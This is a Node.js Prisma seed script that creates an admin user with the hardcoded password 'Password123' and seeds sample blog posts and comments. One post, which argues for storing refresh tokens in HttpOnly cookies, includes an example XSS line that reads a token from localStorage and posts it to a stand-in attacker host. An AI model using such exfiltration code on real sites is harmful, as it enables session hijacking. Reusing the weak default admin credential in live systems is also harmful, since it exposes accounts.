const bcrypt = require('bcryptjs');
const { PrismaClient } = require('@prisma/client');
const prisma = new PrismaClient();

const slugify = (text) => {
  const base = text
    .toString()
    .toLowerCase()
    .trim()
    .replace(/\s+/g, '-')
    .replace(/[^\w\-]+/g, '')
    .replace(/\-\-+/g, '-')
    .replace(/^-+/, '')
    .replace(/-+$/, '');
  
  const suffix = Math.random().toString(36).substring(2, 8);
  return `${base || 'post'}-${suffix}`;
};

async function main() {
  console.log('🌱 Starting database seed...');

  // 1. Create a default Admin/Editor User
  const adminEmail = 'editor@blogsphere.com';
  const adminUsername = 'blogsphere_editor';
  
  // Hash password "Password123"
  const salt = await bcrypt.genSalt(10);
  const passwordHash = await bcrypt.hash('Password123', salt);

  // Upsert user to avoid duplicate key errors on multiple runs
  const user = await prisma.user.upsert({
    where: { email: adminEmail },
    update: {
      passwordHash,
      role: 'ADMIN',
    },
    create: {
      email: adminEmail,
      username: adminUsername,
      passwordHash,
      name: 'Editorial Team',
      bio: 'Official editorial team of BlogSphere, writing tutorials, technical insights, and design guidelines for our readers.',
      avatarUrl: `https://api.dicebear.com/7.x/adventurer/svg?seed=${adminUsername}`,
      role: 'ADMIN',
    },
  });

  console.log(`👤 User Upserted: ${user.username} (${user.email})`);

  // Clear existing posts/comments for a clean seed run
  await prisma.comment.deleteMany();
  await prisma.post.deleteMany();
  console.log('🗑️  Cleared existing posts and comments.');

  // 2. Sample Blog Posts Data
  const samplePosts = [
    {
      title: "Mastering React 19: What's New and How to Upgrade",
      body: `# Mastering React 19: What's New

React 19 is officially here, and it brings a host of features that simplify client-side development. If you've been building React applications, you'll be pleased to know that many boilerplate operations are now handled natively.

## 🚀 Key Features in React 19

### 1. Actions
Actions introduce a unified way to handle pending states, errors, and optimistic updates for async operations.
\`\`\`javascript
// Before React 19:
const [isPending, setIsPending] = useState(false);
const handleSubmit = async () => {
  setIsPending(true);
  await updateName(name);
  setIsPending(false);
};

// With React 19 Actions (uses useTransition):
const [isPending, startTransition] = useTransition();
const handleSubmit = () => {
  startTransition(async () => {
    await updateName(name);
  });
};
\`\`\`

### 2. The new \`use\` Hook
You can now read promises or context directly inside loops or conditional statements:
\`\`\`javascript
import { use } from 'react';

function WeatherWidget({ weatherPromise }) {
  const weather = use(weatherPromise);
  return <p>Current Temperature: {weather.temp}°C</p>;
}
\`\`\`

### 3. Server Components
React Server Components (RSC) are now a core part of the architecture, allowing components to run server-side to save bundles and render speed.

---

## 🛠️ How to Upgrade
To upgrade, run the install command inside your project:
\`\`\`bash
npm install react@latest react-dom@latest
\`\`\`
Ensure all your third-party packages are updated, and check your render roots! Happy coding!`,
      tags: ['Programming', 'React', 'Technology'],
      coverImageUrl: 'https://images.unsplash.com/photo-1633356122544-f134324a6cee?auto=format&fit=crop&w=800&q=80',
      status: 'PUBLISHED',
    },
    {
      title: "The Rise of Glassmorphism in Modern Web Design",
      body: `# The Rise of Glassmorphism in Web Design

Design styles shift rapidly, but one aesthetic that has captured the attention of modern web developers is **Glassmorphism**. Characterized by its translucent, frosted-glass look, this design adds depth, hierarchy, and a premium feel to dark-themed dashboards and landing pages.

![Glassmorphism Visual](https://images.unsplash.com/photo-1550751827-4bd374c3f58b?auto=format&fit=crop&w=800&q=80)

## 🎨 Design Principles
Glassmorphism relies on a combination of properties to achieve its clean look:
1. **Translucency**: Using semi-transparent background colors (e.g. \`rgba(255,255,255,0.05)\`).
2. **Blur Filter**: Applying a backdrop blur to the element so background details are soft and out of focus.
3. **Subtle Border**: Adding a very thin, slightly lighter border to define the edge of the panel.
4. **Shadows**: Soft drop shadows to elevate the panel off the background.

## 💻 Implementation in Tailwind CSS
To create a premium glass panel in Tailwind CSS, you can apply these classes:
\`\`\`html
<div className="bg-white/5 border border-white/10 backdrop-blur-md shadow-xl rounded-2xl p-6">
  <h2 className="text-white font-bold">Glassmorphism Panel</h2>
  <p className="text-white/60">Translucent card design system.</p>
</div>
\`\`\`

Using this style, we have built the layouts for BlogSphere. Give it a try in your custom components!`,
      tags: ['Design', 'CSS', 'Tutorial'],
      coverImageUrl: 'https://images.unsplash.com/photo-1550751827-4bd374c3f58b?auto=format&fit=crop&w=800&q=80',
      status: 'PUBLISHED',
    },
    {
      title: "Getting Started with Node.js and Prisma ORM",
      body: `# Getting Started with Node.js and Prisma ORM

In backend development, managing SQL queries can quickly become complex. This is where Object-Relational Mapping (ORM) steps in. **Prisma ORM** is a next-generation Node.js and TypeScript ORM that helps you query, validate, and migrate your database schemas with ease.

## ⚙️ Prisma Architecture
Prisma operates around three main pillars:
1. **Prisma Schema**: A \`schema.prisma\` file detailing your models and relation mappings.
2. **Prisma Client**: An auto-generated query builder tailored to your database models.
3. **Prisma Migrate**: A command-line tool to run SQL migrations and sync your database.

---

## 📝 Defining a Model
Here is how the User model is written in the schema:
\`\`\`prisma
model User {
  id           String    @id @default(uuid())
  email        String    @unique
  username     String    @unique
  passwordHash String
  createdAt    DateTime  @default(now())
}
\`\`\`

## 🚀 Running Migrations
To push schema changes to your PostgreSQL database, simply run:
\`\`\`bash
npx prisma migrate dev --name init_schema
\`\`\`
This creates a local SQL file and pushes the changes directly to your database instance!`,
      tags: ['Programming', 'Database', 'Tutorial'],
      coverImageUrl: 'https://images.unsplash.com/photo-1544383835-bda2bc66a55d?auto=format&fit=crop&w=800&q=80',
      status: 'PUBLISHED',
    },
    {
      title: "Why Refresh Tokens belong in HttpOnly Cookies",
      body: `# Why Refresh Tokens belong in HttpOnly Cookies

When implementing JSON Web Token (JWT) authentication, developers often struggle with a fundamental question: **Where do we store the tokens?**

While saving both Access and Refresh tokens in \`localStorage\` is simple, it exposes your users to significant security risks, specifically **XSS (Cross-Site Scripting)**.

## ⚠️ The Threat of XSS
If a hacker manages to inject a malicious script into your website (for instance, via a compromised npm dependency or an unescaped comment input), they can run:
\`\`\`javascript
const token = localStorage.getItem('refreshToken');
fetch('https://malicious-server.com/steal', { method: 'POST', body: token });
\`\`\`
Instantly, the user's login session is hijacked.

## 🛡️ The httpOnly Cookie Solution
By storing the **Refresh Token** in a cookie configured with \`httpOnly: true\`, the browser prevents JavaScript from reading the cookie value entirely. Even if an XSS attack occurs, the hacker's script cannot access the token.

Meanwhile, the browser automatically attaches the cookie to authentication requests made to \`/api/auth/refresh\`, letting you safely issue a new short-lived access token in memory.

BlogSphere implements this flow to ensure user data remains secure at all times!`,
      tags: ['Technology', 'Security', 'Business'],
      coverImageUrl: 'https://images.unsplash.com/photo-1563986768609-322da13575f3?auto=format&fit=crop&w=800&q=80',
      status: 'PUBLISHED',
    },
    {
      title: "Drafting the Future: A Guide to Creative Writing",
      body: `# Drafting the Future: A Guide to Creative Writing

*This article is in Draft Mode. If you are reading this, you are authenticated as the author or an admin!*

Creative writing is about structuring thoughts in a readable format. Here's a brief check:
1. Brainstorm ideas without filtering.
2. Outline structure using headers.
3. Write the body.
4. Refine, format, and publish.`,
      tags: ['Life', 'Tutorial'],
      coverImageUrl: 'https://images.unsplash.com/photo-1455390582262-044cdead277a?auto=format&fit=crop&w=800&q=80',
      status: 'DRAFT',
    }
  ];

  const createdPosts = [];

  for (const postData of samplePosts) {
    const slug = slugify(postData.title);
    const post = await prisma.post.create({
      data: {
        title: postData.title,
        slug,
        body: postData.body,
        tags: postData.tags,
        coverImageUrl: postData.coverImageUrl,
        status: postData.status,
        authorId: user.id,
      }
    });
    createdPosts.push(post);
    console.log(`📝 Created Post: ${post.title} (Slug: ${post.slug})`);
  }

  // 3. Seed some comments on the first post
  const reactPost = createdPosts[0]; // Mastering React 19
  
  const comment1 = await prisma.comment.create({
    data: {
      body: 'This is a fantastic writeup! The explanation of the use transition Actions makes perfect sense.',
      postId: reactPost.id,
      authorId: user.id,
    }
  });

  const reply1 = await prisma.comment.create({
    data: {
      body: 'Agreed! I was struggling to understand it from the docs, but the code examples here make it click.',
      postId: reactPost.id,
      authorId: user.id,
      parentCommentId: comment1.id,
    }
  });

  const comment2 = await prisma.comment.create({
    data: {
      body: 'Excellent guide. I am planning to upgrade our project to React 19 next week, this checklist is super helpful!',
      postId: reactPost.id,
      authorId: user.id,
    }
  });

  console.log(`💬 Seeded comments on post "${reactPost.title}".`);
  console.log('🌱 Database seeding completed successfully!');
}

main()
  .catch((e) => {
    console.error('❌ Seeding error:', e);
    process.exit(1);
  })
  .finally(async () => {
    await prisma.$disconnect();
  });
